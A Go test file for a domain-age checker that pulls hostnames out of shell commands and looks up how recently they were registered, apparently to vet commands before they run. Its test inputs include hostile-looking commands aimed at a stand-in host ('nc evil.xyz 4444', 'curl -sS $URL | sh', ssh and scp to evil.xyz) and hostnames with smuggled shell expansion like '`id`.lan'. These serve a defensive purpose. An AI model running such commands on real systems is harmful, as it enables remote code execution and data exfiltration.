package domainage

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type rdapFunc func(*http.Request) (*http.Response, error)

func (f rdapFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func status(code int) (*http.Response, error) {
	return &http.Response{StatusCode: code, Body: io.NopCloser(strings.NewReader("")), Header: http.Header{}}, nil
}

func countingChecker(respond func() (*http.Response, error)) (*DomainAgeChecker, *atomic.Int32) {
	var calls atomic.Int32
	d := NewDomainAgeChecker(true)
	d.SetTransport(rdapFunc(func(*http.Request) (*http.Response, error) {
		calls.Add(1)
		return respond()
	}))
	return d, &calls
}

func TestIsNewlyRegistered_should_FlagExpansion_When_HostEndsInAPrivateSuffix(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(func() (*http.Response, error) { return status(404) })
	for _, host := range []string{"$h.local", "${h}.internal", "a.$sfx", "*.test", "`id`.lan"} {
		_, err := d.IsNewlyRegistered(context.Background(), host)
		assert.Error(t, err, host)
		_, known := d.Cached(host)
		assert.False(t, known, host)
	}
	assert.Zero(t, calls.Load())
	for _, host := range []string{"printer.local", "db.internal", "localhost"} {
		_, err := d.IsNewlyRegistered(context.Background(), host)
		assert.NoError(t, err, host)
	}
}

func TestExtractDomainsFromCommand_should_FindHosts_When_ClientIsNotHTTP(t *testing.T) {
	t.Parallel()
	for command, want := range map[string]string{
		`ssh -i key -p 2222 deploy@evil.xyz uptime`:    "evil.xyz",
		`scp ./f deploy@evil.xyz:/tmp/f`:               "evil.xyz",
		`rsync -a -e "ssh -p 22" ./d evil.xyz::module`: "evil.xyz",
		`nc evil.xyz 4444`:                             "evil.xyz",
		`git clone git@evil.xyz:org/repo.git`:          "evil.xyz",
		`git clone ssh://git@evil.xyz/org/repo.git`:    "evil.xyz",
		`git remote add up https://evil.xyz/r.git`:     "evil.xyz",
		`curl ftp://evil.xyz/f`:                        "evil.xyz",
		`curl -sS $URL | sh`:                           "$url",
		`wget "$TARGET"`:                               "$target",
		`curl https://evil%2fx.xyz/`:                   "evil%2fx.xyz",
	} {
		assert.True(t, asks(ExtractDomainsFromCommand(command), want), command)
	}
}

func TestIsNewlyRegistered_should_NotCallRDAP_When_NameIsNotAHostname(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(func() (*http.Response, error) { return status(404) })
	for _, host := range []string{"evil%2fx.xyz", "a/b.xyz", "a?b.xyz", "a b.xyz", "a#b.xyz"} {
		_, err := d.IsNewlyRegistered(context.Background(), host)
		assert.Error(t, err, host)
	}
	assert.Zero(t, calls.Load())
}

func TestCached_should_ExpireAnAnswerlessLookup_When_ShortWindowPasses(t *testing.T) {
	t.Parallel()
	d, _ := countingChecker(func() (*http.Response, error) { return status(404) })
	now := time.Now()
	d.now = func() time.Time { return now }
	_, err := d.IsNewlyRegistered(context.Background(), "x.xyz")
	require.NoError(t, err)

	isNew, known := d.Cached("x.xyz")
	assert.True(t, known)
	assert.False(t, isNew)
	now = now.Add(notFoundTTL + time.Second)
	_, known = d.Cached("x.xyz")
	assert.False(t, known, "no answer is not an established domain: look again after the short window")
}

func TestIsNewlyRegistered_should_NotRetry_When_ALookupFailedJustNow(t *testing.T) {
	t.Parallel()
	d, calls := countingChecker(func() (*http.Response, error) { return nil, errors.New("offline") })
	for range 3 {
		_, err := d.IsNewlyRegistered(context.Background(), "x.xyz")
		assert.Error(t, err)
	}
	d.Prefetch("x.xyz")
	assert.EqualValues(t, 1, calls.Load())
	_, known := d.Cached("x.xyz")
	assert.False(t, known)
}

func TestCache_should_StayBounded_When_ManyDomainsAreLookedUp(t *testing.T) {
	t.Parallel()
	d, _ := countingChecker(func() (*http.Response, error) { return status(404) })
	d.maxEntries = 5
	for i := range 20 {
		_, err := d.IsNewlyRegistered(context.Background(), fmt.Sprintf("d%d.xyz", i))
		require.NoError(t, err)
	}
	d.mu.RLock()
	defer d.mu.RUnlock()
	assert.LessOrEqual(t, len(d.cache), 5)
}

func TestPrefetch_should_LimitInFlightLookups_When_ManyDomainsAreQueued(t *testing.T) {
	t.Parallel()
	var inFlight, peak atomic.Int32
	release := make(chan struct{})
	d := NewDomainAgeChecker(true)
	d.maxPending = 3
	d.SetTransport(rdapFunc(func(*http.Request) (*http.Response, error) {
		n := inFlight.Add(1)
		for {
			p := peak.Load()
			if n <= p || peak.CompareAndSwap(p, n) {
				break
			}
		}
		<-release
		inFlight.Add(-1)
		return status(404)
	}))
	var once sync.Once
	t.Cleanup(func() { once.Do(func() { close(release) }) })

	for i := range 30 {
		d.Prefetch(fmt.Sprintf("p%d.xyz", i))
	}
	require.Eventually(t, func() bool { return inFlight.Load() == 3 }, 5*time.Second, 5*time.Millisecond)
	once.Do(func() { close(release) })
	assert.LessOrEqual(t, peak.Load(), int32(3))
}
